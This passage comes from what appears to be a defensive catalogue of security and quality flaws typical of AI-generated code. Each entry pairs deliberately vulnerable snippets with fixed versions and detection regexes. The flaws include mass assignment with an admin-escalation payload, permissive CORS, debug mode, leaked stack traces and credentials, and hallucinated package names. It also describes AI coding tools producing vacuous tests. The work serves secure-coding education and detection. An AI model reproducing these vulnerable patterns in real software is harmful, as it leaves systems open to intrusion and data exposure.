  // Attack: POST {"role": "admin", "verified": true}
  res.json(user);
});
```

```python
# Django: using request.data directly
@api_view(['PUT'])
def update_user(request, user_id):
    user = User.objects.get(id=user_id)
    for key, value in request.data.items():
        setattr(user, key, value)  # Sets ANY attribute including is_admin
    user.save()
```

#### Correct/Fixed Code Examples

```javascript
app.put('/api/users/:id', authMiddleware, async (req, res) => {
  // Explicitly allowlist updateable fields
  const allowedFields = ['name', 'email', 'bio'];
  const updates = {};
  for (const field of allowedFields) {
    if (req.body[field] !== undefined) {
      updates[field] = req.body[field];
    }
  }
  const user = await User.findByIdAndUpdate(req.params.id, updates);
  res.json(user);
});
```

#### Detection Strategy

**Regex:**
```
findByIdAndUpdate\s*\(.*req\.body\s*\)
\.update\s*\(.*req\.body
setattr\s*\(.*request\.data
Object\.assign\s*\(\s*\w+\s*,\s*req\.body
\{\.\.\.req\.body\}
```

---

### VC-035: Missing Rate Limiting

**CWE Mapping:** CWE-770 (Allocation of Resources Without Limits or Throttling)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.3-7.5
**Prevalence in AI code:** DryRun 2026 found rate limiting middleware was "defined but never connected" in AI-generated code
**Languages affected:** All web frameworks
**AI tools known to produce this:** All major AI tools

#### Why AI Produces This

AI generates rate limiting code that looks complete but isn't applied to routes. The middleware is defined in a utility file but never imported or used. This is a pattern unique to AI — the model generates the component but doesn't wire it into the application.

#### Vulnerable Code Examples

```javascript
// Rate limiter is defined...
const rateLimit = require('express-rate-limit');
const limiter = rateLimit({ windowMs: 15 * 60 * 1000, max: 100 });

// ...but never used on sensitive routes
app.post('/api/login', async (req, res) => { /* no limiter */ });
app.post('/api/forgot-password', async (req, res) => { /* no limiter */ });
app.post('/api/transfer', async (req, res) => { /* no limiter */ });
```

#### Detection Strategy

**Semantic analysis:**
- Check if rate limiting middleware is imported/defined but not applied to auth/financial routes
- Check for complete absence of rate limiting on login, password reset, and payment endpoints

---

## Category 6: Dependency & Supply Chain

### VC-036: Hallucinated Package Names (Slopsquatting)

**CWE Mapping:** CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 8.1-9.8
**Prevalence in AI code:** **19.7% of all package references** are hallucinated (Spracklen et al. USENIX 2025, 576K samples); commercial models 5.2%, open-source 21.7%; 43% repeat consistently
**Languages affected:** JavaScript (npm), Python (PyPI), Rust (crates.io), Go (pkg.go.dev)
**AI tools known to produce this:** All LLMs; open-source models 4x worse than commercial

#### Why AI Produces This

LLMs predict the next most likely token. Package names are essentially arbitrary strings. When a model encounters a context that calls for a package (e.g., "I need a library for X"), it generates the most plausible-sounding name — which often doesn't correspond to a real package. 38% are "conflations" (combining real package name fragments like `express-mongoose`), 13% are typo variants, and 51% are pure fabrications.

**Why this is exploitable:** Attackers register the hallucinated names on npm/PyPI and add malicious code. Because the same models hallucinate the same names consistently (43% repeat rate), the attack surface is predictable and exploitable at scale.

**Real-world exploitation:**
- **PhantomRaven** (Nov 2025-Feb 2026): 88 malicious npm packages exploiting hallucinated names
- **react-codeshift** (Jan 2026): Hallucinated name spread to 237 GitHub repos
- **huggingface-cli**: Received 30,000+ downloads in 3 months as a claimed hallucinated name

#### Vulnerable Code Examples

```javascript
// AI-generated package.json with hallucinated packages
{
  "dependencies": {
    "express-mongoose": "^2.1.0",      // Doesn't exist (conflation)
    "react-codeshift": "^1.0.0",       // Doesn't exist (hallucination)
    "flask-graphql-auth": "^0.5.0",    // Doesn't exist
    "django-rest-swagger": "^3.0.0",   // Deprecated, removed from PyPI
    "node-fetch-retry": "^1.0.0"       // May or may not exist
  }
}
```

```python
# AI-generated requirements.txt
flask-restful-swagger==0.20
django-cors-middleware==1.0  # Doesn't exist (real: django-cors-headers)
python-jwt==4.0              # Doesn't exist (real: PyJWT)
huggingface-cli==0.1.0       # Claimed hallucinated name
```

#### Detection Strategy

**Registry verification (primary approach):**
- Parse `package.json`, `requirements.txt`, `Cargo.toml`, `go.mod`
- For each dependency, query the corresponding registry API:
  - npm: `https://registry.npmjs.org/{package}`
  - PyPI: `https://pypi.org/pypi/{package}/json`
  - crates.io: `https://crates.io/api/v1/crates/{package}`
- Flag packages that return 404 or have very few downloads / recent creation date

**Heuristic patterns (secondary):**
- Package names that combine two well-known package names (e.g., `express-mongoose`, `react-redux-saga-toolkit`)
- Package names that are close to but not exactly matching popular packages
- Packages with download counts < 100 and creation date within the last 6 months

**False positive considerations:**
- Private/internal packages not on public registries
- Packages that have been recently renamed or deprecated

#### Auto-Fix Feasibility

**Partially automatable.** Can identify hallucinated packages and suggest real alternatives based on edit distance and functionality matching. Cannot automatically determine the correct replacement without understanding the intended functionality.

---

### VC-037: Deprecated / Vulnerable Dependencies

**CWE Mapping:** CWE-1104 (Use of Unmaintained Third-Party Components)
**Severity:** MEDIUM to HIGH (depends on the specific vulnerability)
**CVSS v3.1 Estimate:** Variable
**Prevalence in AI code:** **44-49% of AI-imported dependency versions** had known vulnerabilities (Endor Labs 2025)
**Languages affected:** All languages
**AI tools known to produce this:** All — trained on code that used whatever version was current at training time

#### Detection Strategy

- Cross-reference imported packages against vulnerability databases (OSV, NVD, Snyk DB)
- Check package age and maintenance status
- Flag packages deprecated by their maintainers

---

### VC-038: Excessive Dependencies

**CWE Mapping:** CWE-1104
**Severity:** LOW to MEDIUM
**Prevalence in AI code:** Common; AI adds lodash for one function, moment.js when native Date/Intl works
**Languages affected:** JavaScript (npm), Python (PyPI)

#### Vulnerable Code Examples

```javascript
// AI installs all of lodash (70KB+) for a single function
const _ = require('lodash');
const debounced = _.debounce(handler, 300);

// moment.js (300KB) for simple date formatting
const moment = require('moment');
const formatted = moment().format('YYYY-MM-DD');
```

#### Correct/Fixed Code Examples

```javascript
// Native debounce (no dependency)
function debounce(fn, ms) {
  let timer;
  return (...args) => {
    clearTimeout(timer);
    timer = setTimeout(() => fn(...args), ms);
  };
}

// Native date formatting
const formatted = new Date().toISOString().split('T')[0];

// Or use Intl.DateTimeFormat for locale-aware formatting
const formatted = new Intl.DateTimeFormat('en-CA').format(new Date());
```

#### Detection Strategy

- Analyze imports: if only 1-2 functions from a large library are used, flag it
- Compare against a list of commonly over-imported packages (lodash, moment, underscore, etc.)

---

## Category 7: Error Handling & Logging

### VC-039: Swallowed Exceptions

**CWE Mapping:** CWE-390 (Detection of Error Condition Without Action)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 4.0-5.3
**Prevalence in AI code:** 11 instances (1.75%) in Fu et al.; very common in AI-generated async code
**Languages affected:** All languages
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```python
# Pattern 1: Empty except
try:
    result = process_payment(order)
except Exception:
    pass  # Silently swallows payment failure!

# Pattern 2: Catch-all with only logging
try:
    user = authenticate(credentials)
except Exception as e:
    print(f"Error: {e}")  # Logs but doesn't handle — execution continues
    # Code below assumes user is authenticated!
```

```javascript
// Pattern 1: Empty catch
try {
  await processPayment(order);
} catch (e) {
  // Silently fails — order appears successful
}

// Pattern 2: console.log only
try {
  const user = await authenticate(token);
} catch (e) {
  console.error(e);
  // Falls through — user is undefined
}
```

#### Detection Strategy

**AST patterns:**
- `try/except` with empty handler body or body containing only `pass`
- `try/catch` with empty handler or handler containing only `console.log/error`
- Catch handler that doesn't re-throw, return error, or call error-handling function

**Regex:**
```
except.*:\s*\n\s*pass
catch\s*\([^)]*\)\s*\{\s*\}
catch\s*\([^)]*\)\s*\{\s*console\.(log|error)
```

---

### VC-040: Sensitive Data in Error Messages

**CWE Mapping:** CWE-209 (Generation of Error Message Containing Sensitive Information)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.3-6.5
**Languages affected:** All languages
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```javascript
app.use((err, req, res, next) => {
  res.status(500).json({
    error: err.message,
    stack: err.stack,           // Internal file paths
    query: err.sql,             // SQL query structure
    connectionString: err.config // May contain credentials
  });
});
```

```python
@app.errorhandler(500)
def handle_error(e):
    return jsonify(
        error=str(e),
        traceback=traceback.format_exc(),  # Full stack trace
        database=app.config['SQLALCHEMY_DATABASE_URI']  # DB credentials
    ), 500
```

#### Correct/Fixed Code Examples

```javascript
app.use((err, req, res, next) => {
  // Log detailed error internally
  logger.error('Unhandled error', {
    error: err.message,
    stack: err.stack,
    requestId: req.id
  });

  // Send generic message to client
  res.status(500).json({
    error: 'Internal server error',
    requestId: req.id  // For support reference only
  });
});
```

#### Detection Strategy

**Regex:**
```
res\.(json|send)\s*\(.*stack
res\.(json|send)\s*\(.*traceback
jsonify\s*\(.*traceback
jsonify\s*\(.*config\[
err\.(sql|config|connection)
```

---

### VC-041: Missing Error Handling on Async Operations

**CWE Mapping:** CWE-755 (Improper Handling of Exceptional Conditions)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 4.0-5.3
**Languages affected:** JavaScript/TypeScript (most impacted), Python
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```javascript
// Pattern 1: Unhandled promise rejection
app.get('/api/data', (req, res) => {
  fetchData().then(data => res.json(data));
  // No .catch() — unhandled rejection crashes the process
});

// Pattern 2: Missing try/catch in async handler
app.get('/api/users', async (req, res) => {
  const users = await User.findAll(); // Throws on DB error
  res.json(users);
  // No try/catch — Express default error handler sends ugly 500
});

// Pattern 3: Promise.all without error handling
const results = await Promise.all([
  fetchUsers(),
  fetchOrders(),
  fetchProducts()
]);
// One failure rejects everything — no partial results
```

#### Correct/Fixed Code Examples

```javascript
// Use an async error wrapper
const asyncHandler = (fn) => (req, res, next) =>
  Promise.resolve(fn(req, res, next)).catch(next);

app.get('/api/users', asyncHandler(async (req, res) => {
  const users = await User.findAll();
  res.json(users);
}));

// Promise.allSettled for independent operations
const results = await Promise.allSettled([
  fetchUsers(),
  fetchOrders(),
  fetchProducts()
]);
const successful = results
  .filter(r => r.status === 'fulfilled')
  .map(r => r.value);
```

---

## Category 8: Resource Management

### VC-042: Database Connection Leaks

**CWE Mapping:** CWE-772 (Missing Release of Resource after Effective Lifetime)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.3-6.5
**Prevalence in AI code:** 4.62% of all weaknesses (Fu et al.)
**Languages affected:** Python, JavaScript, Java, Go

#### Vulnerable Code Examples

```python
# Connection opened but never closed on error path
def get_user(user_id):
    conn = psycopg2.connect(DATABASE_URL)
    cursor = conn.cursor()
    cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))
    user = cursor.fetchone()
    conn.close()  # Never reached if execute() throws
    return user
```

```javascript
app.get('/api/data', async (req, res) => {
  const client = await pool.connect();
  const result = await client.query('SELECT * FROM data');
  res.json(result.rows);
  client.release();  // Never reached if query throws
});
```

#### Correct/Fixed Code Examples

```python
def get_user(user_id):
    with psycopg2.connect(DATABASE_URL) as conn:
        with conn.cursor() as cursor:
            cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))
            return cursor.fetchone()
```

```javascript
app.get('/api/data', async (req, res) => {
  const client = await pool.connect();
  try {
    const result = await client.query('SELECT * FROM data');
    res.json(result.rows);
  } finally {
    client.release();  // Always releases, even on error
  }
});
```

#### Detection Strategy

**AST patterns:**
- Resource acquisition (connect, open) without corresponding `with`/`try-finally`/`using` block
- `client.release()` or `conn.close()` not in a `finally` block

---

### VC-043: File Handle Leaks

**CWE Mapping:** CWE-772
**Severity:** LOW
**Languages affected:** Python, Java, Go

#### Vulnerable Code Examples

```python
def read_config(path):
    f = open(path, 'r')
    data = json.load(f)
    return data  # f.close() never called; leaked if json.load throws
```

#### Correct/Fixed Code

```python
def read_config(path):
    with open(path, 'r') as f:
        return json.load(f)
```

#### Detection Strategy

**Regex:**
```
\w+\s*=\s*open\s*\(  # open() without with statement
```

Check for `open()` calls not inside a `with` block.

---

### VC-044: Memory Leaks

**CWE Mapping:** CWE-401 (Missing Release of Memory after Effective Lifetime)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.3-6.5
**Languages affected:** JavaScript (most impacted), Python, Java

#### Vulnerable Code Examples

```javascript
// Pattern 1: Event listeners never removed
class DataFetcher extends React.Component {
  componentDidMount() {
    window.addEventListener('resize', this.handleResize);
    this.interval = setInterval(this.fetchData, 5000);
  }
  // Missing componentWillUnmount — listeners/timers leak
}

// Pattern 2: Growing array (unbounded cache)
const cache = [];
app.get('/api/data', (req, res) => {
  const result = computeExpensiveData(req.query);
  cache.push(result);  // Grows forever
  res.json(result);
});

// Pattern 3: Closure holding reference
function createProcessor(largeData) {
  return function process() {
    // Even if largeData isn't used, the closure holds a reference
    return computeSomething();
  };
}
```

#### Correct/Fixed Code

```javascript
// React: cleanup in useEffect
useEffect(() => {
  const handleResize = () => setWidth(window.innerWidth);
  window.addEventListener('resize', handleResize);
  const interval = setInterval(fetchData, 5000);

  return () => {  // Cleanup function
    window.removeEventListener('resize', handleResize);
    clearInterval(interval);
  };
}, []);

// Bounded cache with LRU
const LRU = require('lru-cache');
const cache = new LRU({ max: 500 });
```

#### Detection Strategy

**AST patterns (React-specific):**
- `addEventListener` without corresponding `removeEventListener` in cleanup
- `setInterval`/`setTimeout` without `clearInterval`/`clearTimeout` in cleanup
- `useEffect` with subscription setup but no return cleanup function

---

### VC-045: Missing HTTP Request Timeouts

**CWE Mapping:** CWE-400 (Uncontrolled Resource Consumption)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.3-6.5
**Languages affected:** All languages

#### Vulnerable Code Examples

```python
# No timeout — blocks forever if server doesn't respond
response = requests.get('https://api.example.com/data')
```

```javascript
// No timeout
const response = await fetch('https://api.example.com/data');

// axios without timeout
const response = await axios.get('https://api.example.com/data');
```

#### Correct/Fixed Code Examples

```python
response = requests.get('https://api.example.com/data', timeout=10)
```

```javascript
const controller = new AbortController();
const timeout = setTimeout(() => controller.abort(), 10000);
const response = await fetch('https://api.example.com/data', {
  signal: controller.signal
});
clearTimeout(timeout);
```

#### Detection Strategy

**Regex:**
```
requests\.(get|post|put|delete|patch)\s*\([^)]*\)(?!.*timeout)
axios\.(get|post|put|delete|patch)\s*\([^)]*\)(?!.*timeout)
fetch\s*\([^)]*\)(?!.*signal)
```

---

## Category 9: Concurrency & Race Conditions

### VC-046: Non-Atomic Read-Modify-Write

**CWE Mapping:** CWE-362 (Concurrent Execution Using Shared Resource with Improper Synchronization)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.0-8.1
**Languages affected:** All languages, especially JavaScript (async) and Python
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```python
# Pattern: check-then-act on shared resource
async def decrement_stock(product_id, quantity):
    product = await Product.get(id=product_id)
    if product.stock >= quantity:
        product.stock -= quantity  # Race: another request reads old value
        await product.save()
        return True
    return False
# Two concurrent requests can both read stock=1, both succeed, stock goes to -1
```

```javascript
// Same pattern in Node.js
app.post('/api/purchase', async (req, res) => {
  const product = await Product.findById(req.body.productId);
  if (product.stock >= req.body.quantity) {
    product.stock -= req.body.quantity;
    await product.save();
    res.json({ success: true });
  }
});
```

#### Correct/Fixed Code Examples

```python
# Use atomic database operation
from django.db.models import F

async def decrement_stock(product_id, quantity):
    updated = await Product.objects.filter(
        id=product_id,
        stock__gte=quantity  # Check in the WHERE clause
    ).update(
        stock=F('stock') - quantity  # Atomic decrement
    )
    return updated > 0
```

```sql
-- Database-level atomic operation
UPDATE products
SET stock = stock - $1
WHERE id = $2 AND stock >= $1
RETURNING stock;
```

#### Detection Strategy

**Pattern:** Look for read → check → modify → save sequences on the same object without locking:
- `findById` → condition check → property modification → `save()`
- `SELECT` → application logic → `UPDATE` (without `SELECT FOR UPDATE`)

---

### VC-047: TOCTOU Race Conditions

**CWE Mapping:** CWE-367 (Time-of-check Time-of-use)
**Severity:** MEDIUM to HIGH
**CVSS v3.1 Estimate:** 5.9-7.0
**Languages affected:** All languages

#### Vulnerable Code Examples

```python
import os

def safe_write(filepath, content):
    if os.path.exists(filepath):      # Time of CHECK
        raise FileExistsError("File already exists")
    with open(filepath, 'w') as f:    # Time of USE — file may now exist
        f.write(content)
```

```python
# Auth check TOCTOU
def transfer(request):
    if request.user.balance >= amount:  # CHECK
        # ... other processing ...
        request.user.balance -= amount   # USE — balance may have changed
        request.user.save()
```

#### Correct/Fixed Code Examples

```python
import os

def safe_write(filepath, content):
    try:
        fd = os.open(filepath, os.O_CREAT | os.O_EXCL | os.O_WRONLY)
        with os.fdopen(fd, 'w') as f:
            f.write(content)
    except FileExistsError:
        raise
```

---

## Category 10: Configuration & Deployment

### VC-048: Overly Permissive CORS

**CWE Mapping:** CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 5.9-7.5
**Prevalence in AI code:** Extremely common; AI defaults to `origin: '*'`
**Languages affected:** JavaScript (Express), Python (Django, Flask), Java (Spring)
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```javascript
// Pattern 1: Wildcard with credentials (invalid but attempted)
app.use(cors({ origin: '*', credentials: true }));

// Pattern 2: Dynamic origin reflection (reflects any origin)
app.use(cors({
  origin: (origin, callback) => callback(null, true), // Allows ALL origins
  credentials: true
}));

// Pattern 3: Regex that's too permissive
app.use(cors({
  origin: /example\.com$/,  // Matches evil-example.com too!
  credentials: true
}));
```

#### Correct/Fixed Code Examples

```javascript
const ALLOWED_ORIGINS = new Set([
  'https://app.example.com',
  'https://admin.example.com'
]);

app.use(cors({
  origin: (origin, callback) => {
    if (!origin || ALLOWED_ORIGINS.has(origin)) {
      callback(null, true);
    } else {
      callback(new Error('Not allowed by CORS'));
    }
  },
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'DELETE'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  maxAge: 86400
}));
```

#### Detection Strategy

**Regex:**
```
origin\s*:\s*['"]\*['"]
CORS_ALLOW_ALL_ORIGINS\s*=\s*True
cors\(\s*\{?\s*\)  # cors() with no config (allows all)
origin.*callback\s*\(\s*null\s*,\s*true\s*\)
```

---

### VC-049: Debug Mode in Production

**CWE Mapping:** CWE-215 (Sensitive Information in Debugging Code), CWE-489 (Active Debug Code)
**Severity:** MEDIUM to HIGH
**CVSS v3.1 Estimate:** 5.3-7.5
**Languages affected:** Python (Django, Flask), JavaScript (Express)
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```python
# Django — AI always generates with DEBUG=True
DEBUG = True
ALLOWED_HOSTS = ['*']

# Flask
app.run(debug=True, host='0.0.0.0')
```

#### Detection Strategy

**Regex:**
```
DEBUG\s*=\s*True
debug\s*[:=]\s*true
app\.run\s*\(.*debug\s*=\s*True
ALLOWED_HOSTS\s*=\s*\[['"]?\*['"]?\]
```

---

### VC-050: Missing Security Headers

**CWE Mapping:** CWE-693 (Protection Mechanism Failure), CWE-1021 (Improper Restriction of Rendered UI Layers)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 4.0-6.5
**Prevalence in AI code:** Nearly universal — AI-generated apps ship with zero security headers
**Languages affected:** All web frameworks

#### Detection Strategy

Check for absence of security header middleware:
- Express: no `helmet()` usage
- Django: missing `SECURE_HSTS_SECONDS`, `X_FRAME_OPTIONS`, `SECURE_CONTENT_TYPE_NOSNIFF`
- Flask: no `flask-talisman` import
- Spring: no `SecurityFilterChain` with headers configuration

---

### VC-051: Exposed Sensitive Files

**CWE Mapping:** CWE-538 (Insertion of Sensitive Information into Externally-Accessible File/Directory)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 5.3-7.5
**Languages affected:** All

#### Vulnerable Code Examples

```javascript
// Serves entire project directory including .env, .git
app.use(express.static('.'));
app.use(express.static(__dirname));
```

#### Detection Strategy

**Regex:**
```
express\.static\s*\(\s*['"]\.['"]
express\.static\s*\(\s*__dirname\s*\)
express\.static\s*\(\s*process\.cwd
```

---

### VC-052: Listening on 0.0.0.0 Without Restrictions

**CWE Mapping:** CWE-668 (Exposure of Resource to Wrong Sphere)
**Severity:** LOW to MEDIUM
**Languages affected:** All languages

#### Vulnerable Code Examples

```python
# Exposes to all network interfaces
app.run(host='0.0.0.0', port=5000)
```

```javascript
app.listen(3000, '0.0.0.0'); // Accessible from any network
```

#### Detection Strategy

**Regex:**
```
host\s*[:=]\s*['"]0\.0\.0\.0['"]
listen\s*\(\s*\d+\s*,\s*['"]0\.0\.0\.0['"]
```

---

## Category 11: AI-Specific Patterns

These patterns exist BECAUSE AI wrote the code. Human developers rarely produce them.

### VC-053: Hallucinated APIs / Non-Existent Methods

**CWE Mapping:** CWE-676 (Use of Potentially Dangerous Function) — adapted
**Severity:** MEDIUM (causes runtime errors, not security vulnerabilities directly)
**CVSS v3.1 Estimate:** N/A (quality/reliability issue)
**Prevalence in AI code:** Common; documented extensively in the google-genai API migration crisis (GitHub Issue #1606)
**Languages affected:** All languages
**AI tools known to produce this:** All — including Google's own models generating deprecated Google APIs

#### Why AI Produces This

LLMs generate the most statistically likely API call, which may be from an older version of a library, a different library entirely, or purely hallucinated. The model "fills in the blanks" with plausible-looking but non-existent method names.

#### Examples

```python
# google-genai: Uses deprecated GenerativeModel API
from google.generativeai import GenerativeModel
model = GenerativeModel('gemini-pro')
response = model.generate_content("Hello")
# Real API (google-genai): client = genai.Client(); model = client.get_model(...)

# Calling method that doesn't exist on this version
import pandas as pd
df.to_parquet('output.parquet', compression='zstd')  # zstd support was added in later version
```

```javascript
// Using API that was renamed/removed
const result = await fetch(url, { mode: 'no-cors', credentials: 'include' });
// no-cors + credentials: 'include' — contradictory flags, may not work as expected
```

#### Detection Strategy

- **Type checking (TypeScript/mypy):** Most hallucinated APIs will fail type checking
- **Import verification:** Check that imported modules actually export the used symbols
- **Version-aware analysis:** Compare API calls against the installed library version

---

### VC-054: Outdated API Patterns

**CWE Mapping:** CWE-477 (Use of Obsolete Function)
**Severity:** LOW to MEDIUM
**Languages affected:** All languages
**AI tools known to produce this:** All — training data dominated by older patterns

#### Examples

```javascript
// Using componentWillMount (removed in React 18)
class App extends React.Component {
  componentWillMount() { /* ... */ }
}

// Using request library (deprecated since 2020)
const request = require('request');
request.get(url, callback);
```

```python
# Using old-style string formatting in f-string era
query = "SELECT * FROM users WHERE id = %s" % user_id  # Not SQLi, just outdated
```

---

### VC-055: Tautological / Vacuous Tests

**CWE Mapping:** N/A (quality issue)
**Severity:** MEDIUM (masks real vulnerabilities by providing false confidence)
**Prevalence in AI code:** 6 integrity failures in 275 AI-written tests documented; endemic in AI test generation
**Languages affected:** All languages
**AI tools known to produce this:** All major AI tools

#### Why AI Produces This

AI tests optimize for passing, not for catching bugs. The model generates assertions that mirror the implementation's logic rather than testing it from an independent perspective. This is Goodhart's Law in action — when "passing tests" becomes the target, the tests stop being useful measures.

#### Vulnerable Code Examples (Tests That Test Nothing)

```python
# Pattern 1: Tautological assertion
def test_hash_password():
    result = hash_password("test123")
    assert result is not None  # Always passes unless function crashes
    assert isinstance(result, str)  # Tests the return type, not correctness

# Pattern 2: Testing the mock, not the code
def test_get_user(mocker):
    mock_db = mocker.patch('app.db.get_user')
    mock_db.return_value = {'id': 1, 'name': 'Alice'}
    result = get_user(1)
    assert result == {'id': 1, 'name': 'Alice'}  # Just tests that mock works

# Pattern 3: Assertion-free test (coverage with no verification)
def test_process_payment():
    order = create_test_order()
    result = process_payment(order)  # Called but result never checked
    # No assert statements at all!

# Pattern 4: assertTrue(True)
def test_user_creation():
    user = User.create(name="Test")
    self.assertTrue(True)  # Always passes

# Pattern 5: Happy path only
def test_login():
    result = login("validuser", "validpassword")
    assert result.status == "success"
    # Missing: wrong password, empty password, SQL injection in username,
    # rate limiting, locked account, expired session, etc.
```

```javascript
// Pattern 6: Assertion that always passes
test('processes data', () => {
  const result = processData(input);
  expect(result).toBeDefined();  // undefined would fail, but almost everything passes
});

// Pattern 7: t.Log masquerading as assertion
func TestCalculate(t *testing.T) {
    result := Calculate(5, 3)
    t.Log(result)  // Looks like an assertion in review, but never fails
}
```

#### Detection Strategy

**AST patterns:**
- Test functions with no `assert` / `expect` / `Assert` statements
- `assertTrue(True)` / `expect(true).toBe(true)` / `assert True`
- `assertIsNotNone` / `expect(...).toBeDefined()` as the ONLY assertion (weak)
- `t.Log()` / `console.log()` in test functions without assertions
- Mock setup that returns a value which is then asserted to equal that same value

**Regex:**
```
def\s+test_\w+\(.*\):\s*\n(?!.*assert)
assertTrue\s*\(\s*True\s*\)
expect\s*\(\s*true\s*\)\.toBe\s*\(\s*true\s*\)
t\.Log\s*\(.*\)(?!.*t\.(Error|Fatal|Fail))
```

**Semantic analysis:** Count assertions per test function. Tests with 0-1 weak assertions on functions with complex behavior should be flagged.

#### Auto-Fix Feasibility

**No.** Cannot automatically generate meaningful assertions. Can flag suspicious tests for human review and suggest what SHOULD be tested (edge cases, error paths, security scenarios).

---

### VC-056: N+1 Query Patterns

**CWE Mapping:** CWE-400 (Uncontrolled Resource Consumption) — adapted
**Severity:** MEDIUM
**Prevalence in AI code:** **8x more common** than in human code (CodeRabbit 2025)
**Languages affected:** Python (Django, SQLAlchemy), JavaScript (Sequelize, Prisma), Ruby (ActiveRecord), Java (JPA/Hibernate)
**AI tools known to produce this:** All major AI tools

#### Why AI Produces This

AI generates the simplest data access pattern — load the parent, then loop and load each child. This is the most straightforward code but generates O(N) database queries. The model doesn't consider the query execution plan because it processes code syntactically, not understanding the database round-trip cost.

#### Vulnerable Code Examples

**Django:**
```python
# N+1: One query for posts, then one per post for author
def list_posts(request):
    posts = Post.objects.all()  # SELECT * FROM posts
    data = []
    for post in posts:
        data.append({
            'title': post.title,
            'author': post.author.name,  # SELECT * FROM users WHERE id=? (per post!)
            'comments': post.comments.count()  # SELECT COUNT(*) ... (per post!)
        })
    return JsonResponse(data, safe=False)
```

**Sequelize (Node.js):**
```javascript
app.get('/api/posts', async (req, res) => {
  const posts = await Post.findAll();
  const result = [];
  for (const post of posts) {
    const author = await post.getAuthor();  // Query per post
    const commentCount = await post.countComments();  // Query per post
    result.push({ ...post.toJSON(), author: author.name, commentCount });
  }
  res.json(result);
});
```

#### Correct/Fixed Code Examples

**Django:**
```python
def list_posts(request):
    posts = Post.objects.select_related('author').annotate(
        comment_count=Count('comments')
    ).all()  # Single query with JOIN
    data = [{
        'title': post.title,
        'author': post.author.name,
        'comments': post.comment_count
    } for post in posts]
    return JsonResponse(data, safe=False)
```

**Sequelize:**
```javascript
const posts = await Post.findAll({
  include: [
    { model: Author, attributes: ['name'] },
    { model: Comment, attributes: [] }  // For counting
  ],
  attributes: {
    include: [[sequelize.fn('COUNT', sequelize.col('Comments.id')), 'commentCount']]
  },
  group: ['Post.id', 'Author.id']
});
```

#### Detection Strategy

**AST patterns:**
- For loop / list comprehension containing ORM attribute access that triggers lazy loading
- `.getRelated()` / `.countRelated()` calls inside loops
- Database query methods called inside `for` / `forEach` / `map` iterations

**Regex:**
```
for\s+\w+\s+in\s+\w+\.objects\.(?:all|filter).*:\s*\n.*\.\w+\.
\.forEach\s*\(.*await.*\.(get|count|find)
for.*of.*await.*\.(get|count|find)
```

---

### VC-057: Missing Null/Undefined Checks

**CWE Mapping:** CWE-476 (NULL Pointer Dereference)
**Severity:** LOW to MEDIUM
**Languages affected:** JavaScript/TypeScript, Python, Java
**AI tools known to produce this:** All major AI tools

#### Why AI Produces This

AI models assume complete data structures. Training data typically shows the happy path where all fields are populated. The model doesn't consider that API responses may have null fields, database queries may return no results, and optional parameters may be undefined.

#### Vulnerable Code Examples

```javascript
// Assumes user always exists
app.get('/api/profile', async (req, res) => {
  const user = await User.findById(req.userId);
  res.json({
    name: user.name,           // TypeError if user is null
    email: user.email,
    plan: user.subscription.plan  // TypeError if subscription is null
  });
});
```

```python
def get_user_address(user_id):
    user = User.objects.filter(id=user_id).first()
    return user.address.street  # AttributeError if user is None or address is None
```

---

### VC-058: Quadratic Algorithms Where Linear Exists

**CWE Mapping:** CWE-407 (Inefficient Algorithmic Complexity)
**Severity:** MEDIUM
**Languages affected:** All languages

#### Vulnerable Code Examples

```python
# O(n²) — checking for duplicates
def has_duplicates(items):
    for i in range(len(items)):
        for j in range(i + 1, len(items)):
            if items[i] == items[j]:
                return True
    return False

# O(n) solution
def has_duplicates(items):
    return len(items) != len(set(items))
```

```javascript
// O(n²) — finding common elements
function findCommon(arr1, arr2) {
  return arr1.filter(item => arr2.includes(item));
  // .includes() is O(n), called n times = O(n²)
}

// O(n) solution
function findCommon(arr1, arr2) {
  const set2 = new Set(arr2);
  return arr1.filter(item => set2.has(item));
}
```

#### Detection Strategy

- `.includes()` / `.indexOf()` / `in` operator inside a loop iterating over another collection
- Nested loops over the same or related collections
- `.filter()` with `.includes()` / `.find()` callback

---

### VC-059: Dockerfile Anti-Patterns

**CWE Mapping:** CWE-250 (Execution with Unnecessary Privileges)
**Severity:** MEDIUM
**Languages affected:** Docker
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```dockerfile
# AI-generated Dockerfile with multiple issues
FROM node:20

# No .dockerignore — copies .env, .git, node_modules
COPY . /app
WORKDIR /app

RUN npm install

# Running as root (default)
EXPOSE 3000
CMD ["node", "server.js"]
```

#### Correct/Fixed Code Examples

```dockerfile
# Multi-stage build
FROM node:20-slim AS builder
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci --only=production
COPY . .
RUN npm run build

FROM node:20-slim
WORKDIR /app
# Non-root user
RUN addgroup --system app && adduser --system --ingroup app app
COPY --from=builder --chown=app:app /app/dist ./dist
COPY --from=builder --chown=app:app /app/node_modules ./node_modules
COPY --from=builder --chown=app:app /app/package.json ./

USER app
EXPOSE 3000
CMD ["node", "dist/server.js"]
```

#### Detection Strategy

**Regex in Dockerfiles:**
```
^(?!.*USER\s)  # No USER directive (running as root)
^COPY\s+\.\s   # COPY . without multi-stage
